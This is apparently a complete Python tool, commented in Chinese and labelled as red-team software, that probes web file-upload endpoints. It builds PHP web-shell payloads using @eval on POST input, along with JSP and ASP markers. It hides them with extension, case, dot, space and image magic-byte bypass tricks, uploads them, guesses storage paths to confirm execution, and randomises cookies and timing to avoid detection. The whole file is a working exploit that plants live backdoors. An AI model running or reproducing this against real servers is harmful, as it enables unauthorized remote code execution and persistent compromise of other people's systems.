#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
红队文件上传漏洞探测工具 v3.0
专业红队工具 - 用于自动探测文件上传接口的高危缺陷
"""

import requests
import re
import os
import time
import argparse
import json
import random
import string
from urllib.parse import urljoin, urlparse, unquote, quote

requests.packages.urllib3.disable_warnings()

class UploadScanner:
    def __init__(self, target_url, upload_param='file', proxy=None, timeout=10,
                 verify_ssl=False, custom_dirs=None, dirs_file=None, verify_delay=2,
                 cookies=None, headers=None, min_interval=0.5, max_interval=2.0):
        self.target_url = target_url
        self.upload_param = upload_param
        self.timeout = timeout
        self.verify_ssl = verify_ssl
        self.verify_delay = verify_delay
        self.min_interval = min_interval
        self.max_interval = max_interval
        self.proxies = {'http': proxy, 'https': proxy} if proxy else None
        
        self.session = requests.Session()
        self.results = []
        
        self.VERIFY_MARK = 'vuln_test_confirm_12345'
        
        self.default_dirs = [
            'upload', 'uploads', 'uploaded', 'Upload', 'Uploads',
            'files', 'Files', 'file', 'File',
            'images', 'Images', 'img', 'Img', 'image', 'Image',
            'tmp', 'temp', 'Tmp', 'Temp',
            'cache', 'Cache', 'static', 'Static',
            'public', 'Public', 'assets', 'Assets',
            'media', 'Media', 'attachment', 'attachments',
            'download', 'downloads', 'Download', 'Downloads',
            'data', 'Data', 'storage', 'Storage',
            'userfiles', 'UserFiles', 'user_uploads', 'UserUploads',
            'upfile', 'upfiles', 'Upfile', 'Upfiles',
            'resource', 'resources', 'Resource', 'Resources',
            'pic', 'pics', 'Pic', 'Pics',
            'photo', 'photos', 'Photo', 'Photos',
            'avatar', 'avatars', 'Avatar', 'Avatars',
            'fileupload', 'FileUpload', 'file_upload',
            'admin/upload', 'admin/uploads',
            'api/upload', 'api/uploads',
            'v1/upload', 'v1/uploads',
            'v2/upload', 'v2/uploads',
        ]
        
        self.guess_dirs = self.default_dirs.copy()
        
        if custom_dirs:
            for d in custom_dirs:
                if d not in self.guess_dirs:
                    self.guess_dirs.append(d)
        
        if dirs_file and os.path.exists(dirs_file):
            self._load_dirs_from_file(dirs_file)
        
        self.failure_keywords = [
            '上传失败', 'upload failed', 'upload fail', 'failed to upload',
            '不允许上传', 'not allowed', 'forbidden', 'permission denied',
            '文件类型', 'file type', 'invalid type', 'type not allowed',
            '文件格式', 'file format', 'invalid format',
            '文件扩展名', 'extension', 'invalid extension',
            '文件被拒绝', 'file rejected', 'rejected',
            '无法保存', 'cannot save', 'save failed',
            '超过大小', 'too large', 'exceed', 'size limit',
            '非法文件', 'illegal file', 'malicious',
            '检测到', 'detected', 'blocked',
        ]
        
        self.success_keywords = [
            '上传成功', 'upload success', 'upload successful', 'successfully uploaded',
            '上传完成', 'upload complete', 'upload completed',
            '文件已保存', 'file saved', 'saved successfully',
            '上传路径', 'upload path', 'file path',
            '访问地址', 'access url', 'download url',
            '上传ok', 'upload ok', 'upload: ok',
        ]
        
        if cookies:
            if isinstance(cookies, dict):
                self.session.cookies.update(cookies)
            elif isinstance(cookies, str):
                self._parse_cookie_string(cookies)
        
        if headers:
            self.session.headers.update(headers)
    
    def _load_dirs_from_file(self, filepath):
        """从文件加载自定义目录列表"""
        try:
            with open(filepath, 'r', encoding='utf-8') as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith('#'):
                        line = line.rstrip('/')
                        if line not in self.guess_dirs:
                            self.guess_dirs.append(line)
            print(f"[*] 从文件加载了目录列表: {filepath}")
        except Exception as e:
            print(f"[-] 加载目录文件失败: {e}")
    
    def _parse_cookie_string(self, cookie_string):
        """解析Cookie字符串"""
        cookies = {}
        for item in cookie_string.split(';'):
            item = item.strip()
            if '=' in item:
                key, value = item.split('=', 1)
                cookies[key.strip()] = value.strip()
        self.session.cookies.update(cookies)
    
    def generate_random_session(self):
        """生成随机Session/Cookie，用于绕过某些限制"""
        random_suffix = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
        
        common_cookies = {
            'PHPSESSID': ''.join(random.choices(string.hexdigits.lower(), k=26)),
            'JSESSIONID': ''.join(random.choices(string.hexdigits.upper(), k=32)) + f'.{random_suffix}',
            'ASP.NET_SessionId': ''.join(random.choices(string.ascii_lowercase + string.digits, k=24)),
            'session': ''.join(random.choices(string.hexdigits.lower(), k=32)),
            'token': ''.join(random.choices(string.hexdigits.lower(), k=40)),
            'csrf_token': ''.join(random.choices(string.ascii_letters + string.digits, k=32)),
        }
        
        for key, value in common_cookies.items():
            if key not in self.session.cookies:
                self.session.cookies[key] = value
        
        print(f"[*] 已生成随机Session/Cookie")
    
    def random_wait(self):
        """随机等待一段时间"""
        wait_time = random.uniform(self.min_interval, self.max_interval)
        time.sleep(wait_time)
    
    def normalize_url(self, base_url, path):
        """完善的URL拼接和特殊字符处理"""
        path = unquote(path)
        
        if path.startswith(('http://', 'https://')):
            parsed = urlparse(path)
            encoded_path = quote(parsed.path, safe='/%+')
            new_path = parsed._replace(path=encoded_path)
            return new_path.geturl()
        
        path = re.sub(r'/+', '/', path)
        
        def encode_special_chars(match):
            char = match.group(0)
            if re.match(r'%[0-9A-Fa-f]{2}', char):
                return char
            return quote(char, safe='')
        
        path = re.sub(r'[^a-zA-Z0-9_./%\-]+', encode_special_chars, path)
        
        parsed_base = urlparse(base_url)
        base_path = parsed_base.path
        
        if path.startswith('/'):
            result = f'{parsed_base.scheme}://{parsed_base.netloc}{path}'
        else:
            if base_path and not base_path.endswith('/'):
                base_dir = os.path.dirname(base_path)
                if not base_dir.endswith('/'):
                    base_dir += '/'
            else:
                base_dir = base_path if base_path else '/'
            
            full_path = urljoin(base_dir, path)
            full_path = re.sub(r'/+', '/', full_path)
            
            result = f'{parsed_base.scheme}://{parsed_base.netloc}{full_path}'
        
        return result
    
    def parse_json_response(self, response_text):
        """解析JSON响应，提取实际文件名和路径"""
        extracted = {
            'filenames': [],
            'paths': [],
            'urls': [],
            'success': None
        }
        
        try:
            data = json.loads(response_text)
            
            def find_fields(obj, prefix=''):
                if isinstance(obj, dict):
                    for key, value in obj.items():
                        key_lower = key.lower()
                        
                        if key_lower in ['success', 'status', 'code', 'result']:
                            if isinstance(value, bool):
                                extracted['success'] = value
                            elif isinstance(value, (int, str)):
                                if str(value) in ['1', '200', '0', 'success', 'ok', 'true', 'True']:
                                    extracted['success'] = True
                                elif str(value) in ['0', '400', '403', '500', 'error', 'fail', 'false', 'False']:
                                    extracted['success'] = False
                        
                        filename_keys = ['filename', 'file_name', 'name', 'savename', 'save_name', 
                                        'realname', 'real_name', 'stored_name', 'new_name']
                        if key_lower in filename_keys and isinstance(value, str) and value:
                            extracted['filenames'].append(value)
                        
                        path_keys = ['path', 'filepath', 'file_path', 'savepath', 'save_path', 
                                    'dir', 'directory', 'stored_path', 'relative_path']
                        if key_lower in path_keys and isinstance(value, str) and value:
                            extracted['paths'].append(value)
                        
                        url_keys = ['url', 'link', 'href', 'src', 'location', 'access_url', 
                                   'download_url', 'full_url', 'view_url']
                        if key_lower in url_keys and isinstance(value, str) and value:
                            extracted['urls'].append(value)
                        
                        find_fields(value, f'{prefix}.{key}')
                        
                elif isinstance(obj, list):
                    for i, item in enumerate(obj):
                        find_fields(item, f'{prefix}[{i}]')
            
            find_fields(data)
            
            if 'data' in data and isinstance(data['data'], (dict, list)):
                find_fields(data['data'], 'data')
            
        except json.JSONDecodeError:
            json_pattern = r'\{[^{}]*"[^"]*"[^}]*\}'
            matches = re.findall(json_pattern, response_text)
            for match in matches:
                try:
                    fragment_data = json.loads(match)
                    def check_fragment(obj):
                        if isinstance(obj, dict):
                            for key, value in obj.items():
                                key_lower = key.lower()
                                if key_lower in ['filename', 'file_name', 'name', 'savename'] and isinstance(value, str):
                                    extracted['filenames'].append(value)
                                if key_lower in ['path', 'url', 'link', 'href', 'src'] and isinstance(value, str):
                                    extracted['paths'].append(value)
                                    extracted['urls'].append(value)
                                check_fragment(value)
                        elif isinstance(obj, list):
                            for item in obj:
                                check_fragment(item)
                    check_fragment(fragment_data)
                except:
                    pass
        
        return extracted
    
    def extract_actual_filenames(self, response, original_filename):
        """从响应中提取实际保存的文件名"""
        filenames = []
        text = response.text
        
        json_data = self.parse_json_response(text)
        filenames.extend(json_data['filenames'])
        
        patterns = [
            r'(?:文件名|filename|savename|保存名|实际名|存储名)[\"\'\s:：]*([a-zA-Z0-9_\-./]+\.[a-zA-Z0-9]+)',
            r'[\"\'\s]([a-zA-Z0-9_\-]+_\d{8,}_[a-zA-Z0-9]+\.[a-zA-Z0-9]+)[\"\'\s]',
            r'[\"\'\s](\d{10,14}_[a-zA-Z0-9_\-]+\.[a-zA-Z0-9]+)[\"\'\s]',
            r'[\"\'\s]([0-9a-f]{8}[-_]?[0-9a-f]{4}[-_]?[0-9a-f]{4}[-_]?[0-9a-f]{4}[-_]?[0-9a-f]{12}\.[a-zA-Z0-9]+)[\"\'\s]',
            r'[\"\'\s]([a-zA-Z0-9_\-]*' + re.escape(os.path.splitext(original_filename)[0]) + r'[a-zA-Z0-9_\-]*\.[a-zA-Z0-9]+)[\"\'\s]',
        ]
        
        for pattern in patterns:
            matches = re.findall(pattern, text, re.IGNORECASE)
            for match in matches:
                if match and match not in filenames:
                    if not any(x in match.lower() for x in ['javascript:', 'mailto:', 'http://', 'https://', 'www.']):
                        filenames.append(match)
        
        for path in json_data['paths'] + json_data['urls']:
            filename = os.path.basename(path)
            if filename and '.' in filename and filename not in filenames:
                filenames.append(filename)
        
        if original_filename not in filenames:
            filenames.append(original_filename)
        
        return filenames
    
    def check_upload_success(self, response):
        """增强的上传成功判断逻辑"""
        status_code = response.status_code
        text = response.text.lower()
        
        json_data = self.parse_json_response(response.text)
        if json_data['success'] is not None:
            return json_data['success']
        
        for keyword in self.failure_keywords:
            if keyword.lower() in text:
                fail_patterns = [
                    r'upload.*fail', r'fail.*upload',
                    r'upload.*error', r'error.*upload',
                    r'not.*allow', r'allow.*not',
                    r'invalid.*type', r'type.*invalid',
                    r'file.*reject', r'reject.*file',
                    r'cannot.*upload', r'unable.*upload',
                    r'extension.*not', r'not.*extension',
                    r'file.*block', r'block.*file',
                    r'type.*not.*allow', r'not.*allow.*type',
                ]
                for pattern in fail_patterns:
                    if re.search(pattern, text):
                        return False
        
        for keyword in self.success_keywords:
            if keyword.lower() in text:
                success_patterns = [
                    r'upload.*success', r'success.*upload',
                    r'upload.*complete', r'complete.*upload',
                    r'file.*save', r'save.*file',
                    r'path.*:', r'url.*:',
                    r'上传.*成功', r'成功.*上传',
                    r'successfully.*upload', r'upload.*successfully',
                ]
                for pattern in success_patterns:
                    if re.search(pattern, text):
                        return True
        
        success_codes = [200, 201, 202, 204, 301, 302, 303, 307]
        failure_codes = [400, 401, 403, 404, 405, 413, 415, 500, 501, 502, 503]
        
        if status_code in failure_codes:
            return False
        elif status_code in success_codes:
            return True
        
        return False
    
    def extract_all_paths(self, response, original_filename, actual_filenames=None):
        """从响应中提取所有可能的上传路径"""
        paths = []
        text = response.text
        
        json_data = self.parse_json_response(text)
        
        for url in json_data['urls']:
            if url and url not in paths:
                paths.append(url)
        
        for path in json_data['paths']:
            if path and path not in paths:
                paths.append(path)
        
        html_patterns = [
            r'(?:src|href|data-src|data-href)[\"\']([^\"\']*?(?:\.php|\.php5|\.phtml|\.jsp|\.jspx|\.asp|\.aspx|\.gif|\.jpg|\.jpeg|\.png|\.webp|\.bmp|\.txt))[\"\']',
            r'(https?://[^\s\"\'<>]+?\.(?:php|php5|phtml|jsp|jspx|asp|aspx|gif|jpg|jpeg|png|webp|txt))',
            r'(/[^\s\"\'<>]+?\.(?:php|php5|phtml|jsp|jspx|asp|aspx|gif|jpg|jpeg|png|webp|txt))',
            r'(?:路径|地址|访问|下载)[^\n]*?([a-zA-Z0-9_\-/.]+\.[a-zA-Z0-9]+)',
            r'(?:file|path|url|link)[^\n]*?([a-zA-Z0-9_\-/.]+\.[a-zA-Z0-9]+)',
        ]
        
        for pattern in html_patterns:
            matches = re.findall(pattern, text, re.IGNORECASE)
            for match in matches:
                if isinstance(match, str):
                    if not any(x in match.lower() for x in ['javascript:', 'mailto:', '#', 'jquery', 'vue', 'react', 'angular', 'bootstrap']):
                        if match not in paths:
                            paths.append(match)
        
        filenames_to_use = actual_filenames if actual_filenames else [original_filename]
        
        for filename in filenames_to_use:
            if filename not in paths:
                paths.append(filename)
            
            for directory in self.guess_dirs:
                dir_path = directory.rstrip('/')
                
                combinations = [
                    f'{dir_path}/{filename}',
                    f'/{dir_path}/{filename}',
                    f'./{dir_path}/{filename}',
                    f'../{dir_path}/{filename}',
                ]
                
                for combo in combinations:
                    if combo not in paths:
                        paths.append(combo)
        
        for header_name in ['Location', 'Content-Location', 'X-Location', 'X-File-URL']:
            if header_name in response.headers:
                header_value = response.headers[header_name]
                if header_value and header_value not in paths:
                    paths.append(header_value)
        
        paths = list(dict.fromkeys(paths))
        
        return paths
    
    def generate_payloads(self):
        """生成各种绕过载荷"""
        payloads = []
        
        php_shell = f'<?php echo "{self.VERIFY_MARK}"; @eval($_POST["c"]);?>'
        jsp_shell = f'<% out.println("{self.VERIFY_MARK}"); %>'
        asp_shell = f'<% Response.Write("{self.VERIFY_MARK}") %>'
        
        php_comment_shell = f'<?php /* shell */ echo "{self.VERIFY_MARK}"; @eval($_POST["c"]);?>'
        php_newline_shell = f'\n<?php echo "{self.VERIFY_MARK}"; @eval($_POST["c"]);?>'
        
        dangerous_exts = [
            ('php', php_shell, 'application/x-php'),
            ('php5', php_shell, 'application/x-php'),
            ('php4', php_shell, 'application/x-php'),
            ('php3', php_shell, 'application/x-php'),
            ('phtml', php_shell, 'application/x-php'),
            ('php7', php_shell, 'application/x-php'),
            ('php8', php_shell, 'application/x-php'),
            ('jsp', jsp_shell, 'application/x-jsp'),
            ('jspx', jsp_shell, 'application/x-jsp'),
            ('jspf', jsp_shell, 'application/x-jsp'),
            ('asp', asp_shell, 'application/x-asp'),
            ('aspx', asp_shell, 'application/x-aspx'),
            ('ascx', asp_shell, 'application/x-asp'),
            ('ashx', asp_shell, 'application/x-asp'),
            ('asmx', asp_shell, 'application/x-asp'),
            ('cer', asp_shell, 'application/x-asp'),
            ('asa', asp_shell, 'application/x-asp'),
        ]
        
        dual_exts = [
            ('php.jpg', php_shell, 'image/jpeg'),
            ('php.png', php_shell, 'image/png'),
            ('php.gif', php_shell, 'image/gif'),
            ('php.jpeg', php_shell, 'image/jpeg'),
            ('php.webp', php_shell, 'image/webp'),
            ('php.bmp', php_shell, 'image/bmp'),
            ('php5.jpg', php_shell, 'image/jpeg'),
            ('phtml.jpg', php_shell, 'image/jpeg'),
            ('jsp.jpg', jsp_shell, 'image/jpeg'),
            ('jspx.jpg', jsp_shell, 'image/jpeg'),
            ('asp.jpg', asp_shell, 'image/jpeg'),
            ('aspx.jpg', asp_shell, 'image/jpeg'),
        ]
        
        triple_exts = [
            ('jpg.php.jpg', php_shell, 'image/jpeg'),
            ('png.php.png', php_shell, 'image/png'),
            ('gif.php.gif', php_shell, 'image/gif'),
        ]
        
        case_exts = [
            ('Php', php_shell, 'application/x-php'),
            ('PHP', php_shell, 'application/x-php'),
            ('pHp', php_shell, 'application/x-php'),
            ('phP', php_shell, 'application/x-php'),
            ('PHp', php_shell, 'application/x-php'),
            ('PhP', php_shell, 'application/x-php'),
            ('pHP', php_shell, 'application/x-php'),
            ('Phtml', php_shell, 'application/x-php'),
            ('PHTML', php_shell, 'application/x-php'),
            ('Jsp', jsp_shell, 'application/x-jsp'),
            ('JSP', jsp_shell, 'application/x-jsp'),
            ('Asp', asp_shell, 'application/x-asp'),
            ('ASP', asp_shell, 'application/x-asp'),
        ]
        
        space_exts = [
            ('php ', php_shell, 'application/x-php'),
            ('php5 ', php_shell, 'application/x-php'),
            ('php .jpg', php_shell, 'image/jpeg'),
            ('php5 .jpg', php_shell, 'image/jpeg'),
        ]
        
        dot_exts = [
            ('php.', php_shell, 'application/x-php'),
            ('php5.', php_shell, 'application/x-php'),
            ('php.jpg.', php_shell, 'image/jpeg'),
            ('php5.jpg.', php_shell, 'image/jpeg'),
            ('php..', php_shell, 'application/x-php'),
            ('php.jpg..', php_shell, 'image/jpeg'),
        ]
        
        for name, content, mime in dangerous_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'dangerous_ext'
            })
        
        for name, content, mime in dual_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'dual_ext'
            })
        
        for name, content, mime in triple_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'triple_ext'
            })
        
        for name, content, mime in case_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'case_bypass'
            })
        
        for name, content, mime in space_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'space_bypass'
            })
        
        for name, content, mime in dot_exts:
            payloads.append({
                'name': f'payload.{name}',
                'content': content.encode(),
                'mime': mime,
                'ext': name,
                'type': 'dot_bypass'
            })
        
        gif_magic = b'GIF89a\x01\x00\x01\x00\x80\x01\x00\x00\x00\x00\xff\xff\xff'
        jpg_magic = b'\xff\xd8\xff\xe0\x00\x10JFIF'
        png_magic = b'\x89PNG\r\n\x1a\n'
        bmp_magic = b'BM'
        
        payloads.append({
            'name': 'shell.gif',
            'content': gif_magic + php_newline_shell.encode(),
            'mime': 'image/gif',
            'ext': 'gif',
            'type': 'image_shell_gif'
        })
        
        payloads.append({
            'name': 'shell.gif',
            'content': gif_magic + b'\n/* GIF Image */\n' + php_comment_shell.encode(),
            'mime': 'image/gif',
            'ext': 'gif',
            'type': 'image_shell_gif_comment'
        })
        
        payloads.append({
            'name': 'shell.php.gif',
            'content': gif_magic + php_newline_shell.encode(),
            'mime': 'image/gif',
            'ext': 'php.gif',
            'type': 'image_shell_gif_dual'
        })
        
        payloads.append({
            'name': 'shell.jpg',
            'content': jpg_magic + php_newline_shell.encode(),
            'mime': 'image/jpeg',
            'ext': 'jpg',
            'type': 'image_shell_jpg'
        })
        
        payloads.append({
            'name': 'shell.jpg',
            'content': jpg_magic + b'\xFF\xFE\x00\x00' + php_comment_shell.encode(),
            'mime': 'image/jpeg',
            'ext': 'jpg',
            'type': 'image_shell_jpg_comment'
        })
        
        payloads.append({
            'name': 'shell.php.jpg',
            'content': jpg_magic + php_newline_shell.encode(),
            'mime': 'image/jpeg',
            'ext': 'php.jpg',
            'type': 'image_shell_jpg_dual'
        })
        
        payloads.append({
            'name': 'shell.png',
            'content': png_magic + php_newline_shell.encode(),
            'mime': 'image/png',
            'ext': 'png',
            'type': 'image_shell_png'
        })
        
        payloads.append({
            'name': 'shell.php.png',
            'content': png_magic + php_newline_shell.encode(),
            'mime': 'image/png',
            'ext': 'php.png',
            'type': 'image_shell_png_dual'
        })
        
        return payloads
    
    def try_upload(self, payload):
        """尝试上传单个载荷"""
        try:
            files = {
                self.upload_param: (payload['name'], payload['content'], payload['mime'])
            }
            
            data = {
                'submit': 'upload',
                'Upload': 'Submit'
            }
            
            response = self.session.post(
                self.target_url,
                files=files,
                data=data,
                timeout=self.timeout,
                verify=self.verify_ssl,
                proxies=self.proxies,
                allow_redirects=True
            )
            
            return {
                'success': True,
                'response': response,
                'payload': payload
            }
        except Exception as e:
            return {
                'success': False,
                'error': str(e),
                'payload': payload
            }
    
    def verify_execution(self, possible_paths):
        """
        验证文件是否被解析执行
        带随机间隔，不一次性请求所有路径
        """
        success_paths = []
        
        if self.verify_delay > 0:
            print(f"    [*] 等待 {self.verify_delay} 秒让服务器处理文件...")
            time.sleep(self.verify_delay)
        
        total = len(possible_paths)
        for i, path in enumerate(possible_paths, 1):
            try:
                full_url = self.normalize_url(self.target_url, path)
                
                print(f"    [*] 验证 ({i}/{total}): {full_url[:80]}{'...' if len(full_url) > 80 else ''}")
                
                response = self.session.get(
                    full_url,
                    timeout=self.timeout,
                    verify=self.verify_ssl,
                    proxies=self.proxies
                )
                
                if self.VERIFY_MARK in response.text:
                    print(f"    [+] 代码执行确认!")
                    success_paths.append({
                        'url': full_url,
                        'status_code': response.status_code,
                        'response_preview': response.text[:200] if len(response.text) > 200 else response.text
                    })
                
                if i < total:
                    self.random_wait()
                
            except Exception as e:
                print(f"    [-] 访问失败: {str(e)[:50]}")
                continue
        
        return success_paths
    
    def initial_access(self):
        """首次访问目标，获取Session和Cookie"""
        print(f"[*] 初始化访问目标，获取Session...")
        
        try:
            response = self.session.get(
                self.target_url,
                timeout=self.timeout,
                verify=self.verify_ssl,
                proxies=self.proxies
            )
            
            if self.session.cookies:
                print(f"    [+] 获得Cookie: {dict(self.session.cookies)}")
            
            return response
        except Exception as e:
            print(f"    [-] 初始访问失败: {e}")
            return None
    
    def scan(self):
        """执行完整的扫描流程"""
        print(f"\n{'='*70}")
        print(f"  红队文件上传漏洞探测工具 v3.0")
        print(f"{'='*70}")
        print(f"[*] 目标URL: {self.target_url}")
        print(f"[*] 上传参数: {self.upload_param}")
        print(f"[*] 验证延时: {self.verify_delay} 秒")
        print(f"[*] 请求间隔: {self.min_interval}-{self.max_interval} 秒")
        print(f"[*] 猜解目录: {len(self.guess_dirs)} 个")
        print(f"[*] 验证标记: {self.VERIFY_MARK}")
        print(f"{'='*70}")
        
        self.initial_access()
        
        if not self.session.cookies:
            print(f"[*] 未获取到Cookie，尝试生成随机Session...")
            self.generate_random_session()
        
        print(f"[*] 生成攻击载荷...")
        payloads = self.generate_payloads()
        print(f"[*] 共生成 {len(payloads)} 个攻击载荷")
        print(f"{'='*70}")
        
        total = len(payloads)
        success_count = 0
        
        for i, payload in enumerate(payloads, 1):
            print(f"\n[*] 正在测试 ({i}/{total}): {payload['name']}")
            print(f"    类型: {payload['type']}")
            
            result = self.try_upload(payload)
            
            if not result['success']:
                print(f"    [-] 上传请求失败: {result['error']}")
                continue
            
            response = result['response']
            print(f"    [+] 上传请求完成，状态码: {response.status_code}")
            
            is_success = self.check_upload_success(response)
            
            if not is_success:
                print(f"    [-] 检测到上传失败提示，跳过验证")
                if len(response.text) > 150:
                    print(f"    [-] 响应预览: {response.text[:150]}...")
                else:
                    print(f"    [-] 响应: {response.text}")
                continue
            
            print(f"    [+] 上传可能成功，开始提取路径...")
            
            actual_filenames = self.extract_actual_filenames(response, payload['name'])
            
            if len(actual_filenames) > 1:
                print(f"    [*] 发现可能的实际文件名: {actual_filenames}")
            
            possible_paths = self.extract_all_paths(
                response, 
                payload['name'], 
                actual_filenames
            )
            
            if possible_paths:
                print(f"    [*] 发现 {len(possible_paths)} 个可能的访问路径")
                if len(possible_paths) > 0:
                    print(f"    [*] 前3个路径: {possible_paths[:3]}")
                
                exec_results = self.verify_execution(possible_paths)
                
                if exec_results:
                    for exec_result in exec_results:
                        print(f"\n[!] {'='*50}")
                        print(f"[!] 发现高危漏洞!")
                        print(f"[!] {'='*50}")
                        print(f"[!] 载荷类型: {payload['type']}")
                        print(f"[!] 原始文件名: {payload['name']}")
                        print(f"[!] 访问URL: {exec_result['url']}")
                        print(f"[!] 状态码: {exec_result['status_code']}")
                        print(f"[!] 响应预览: {exec_result['response_preview']}")
                        print(f"[!] {'='*50}\n")
                        
                        success_count += 1
                        self.results.append({
                            'type': payload['type'],
                            'original_filename': payload['name'],
                            'actual_filename': actual_filenames[0] if actual_filenames else payload['name'],
                            'url': exec_result['url'],
                            'status': 'VULNERABLE'
                        })
            else:
                print(f"    [-] 未能从响应中提取任何路径")
            
            print(f"    [*] 等待后继续下一个测试...")
            self.random_wait()
        
        print(f"\n{'='*70}")
        print(f"扫描完成!")
        print(f"{'='*70}")
        print(f"[*] 共测试 {len(payloads)} 个载荷")
        print(f"[*] 发现 {success_count} 个可利用的上传漏洞")
        
        if self.results:
            print(f"\n[!] 漏洞列表:")
            for i, result in enumerate(self.results, 1):
                print(f"\n  {i}. [{result['type']}]")
                print(f"     原始文件名: {result['original_filename']}")
                print(f"     访问URL: {result['url']}")
        
        print(f"\n{'='*70}")
        return self.results


def main():
    parser = argparse.ArgumentParser(
        description='红队文件上传漏洞探测工具 v3.0',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
示例用法:
  基础扫描:
    python3 upload_scanner.py -u http://target.com/upload.php

  带Cookie:
    python3 upload_scanner.py -u http://target.com/upload -c "PHPSESSID=abc123; token=xyz"

  从文件加载目录列表:
    python3 upload_scanner.py -u http://target.com/upload -f dirs.txt

  自定义请求间隔:
    python3 upload_scanner.py -u http://target.com/upload --min-interval 1 --max-interval 3

  完整参数:
    python3 upload_scanner.py 
        -u http://target.com/api/upload 
        -p upfile 
        -c "JSESSIONID=ABC123; csrf_token=XYZ"
        -f my_dirs.txt 
        --custom-dirs private_uploads temp_files
        --verify-delay 3
        --min-interval 0.5
        --max-interval 2.0
        '''
    )
    
    parser.add_argument('-u', '--url', required=True, help='目标上传接口URL')
    parser.add_argument('-p', '--param', default='file', help='上传参数名 (默认: file)')
    parser.add_argument('--proxy', help='代理地址 (如: http://127.0.0.1:8080)')
    parser.add_argument('--timeout', type=int, default=10, help='请求超时时间 (默认: 10秒)')
    parser.add_argument('--ssl-verify', action='store_true', help='验证SSL证书 (默认: False)')
    
    parser.add_argument('-f', '--dirs-file', help='从文件加载自定义猜解目录，每行一个')
    parser.add_argument('--custom-dirs', nargs='+', help='命令行自定义猜解目录，多个用空格分隔')
    
    parser.add_argument('-c', '--cookie', help='Cookie字符串，如: "PHPSESSID=abc; token=xyz"')
    parser.add_argument('-H', '--header', action='append', help='自定义请求头，可多次使用，如: -H "User-Agent: xxx"')
    
    parser.add_argument('--verify-delay', type=int, default=2, help='上传后验证前的延迟秒数 (默认: 2)')
    parser.add_argument('--min-interval', type=float, default=0.5, help='请求最小间隔秒数 (默认: 0.5)')
    parser.add_argument('--max-interval', type=float, default=2.0, help='请求最大间隔秒数 (默认: 2.0)')
    
    args = parser.parse_args()
    
    headers = {}
    if args.header:
        for h in args.header:
            if ':' in h:
                key, value = h.split(':', 1)
                headers[key.strip()] = value.strip()
    
    cookies = None
    if args.cookie:
        cookies = args.cookie
    
    custom_dirs = args.custom_dirs if args.custom_dirs else None
    
    scanner = UploadScanner(
        target_url=args.url,
        upload_param=args.param,
        proxy=args.proxy,
        timeout=args.timeout,
        verify_ssl=args.ssl_verify,
        custom_dirs=custom_dirs,
        dirs_file=args.dirs_file,
        verify_delay=args.verify_delay,
        cookies=cookies,
        headers=headers,
        min_interval=args.min_interval,
        max_interval=args.max_interval
    )
    
    scanner.scan()


if __name__ == '__main__':
    main()
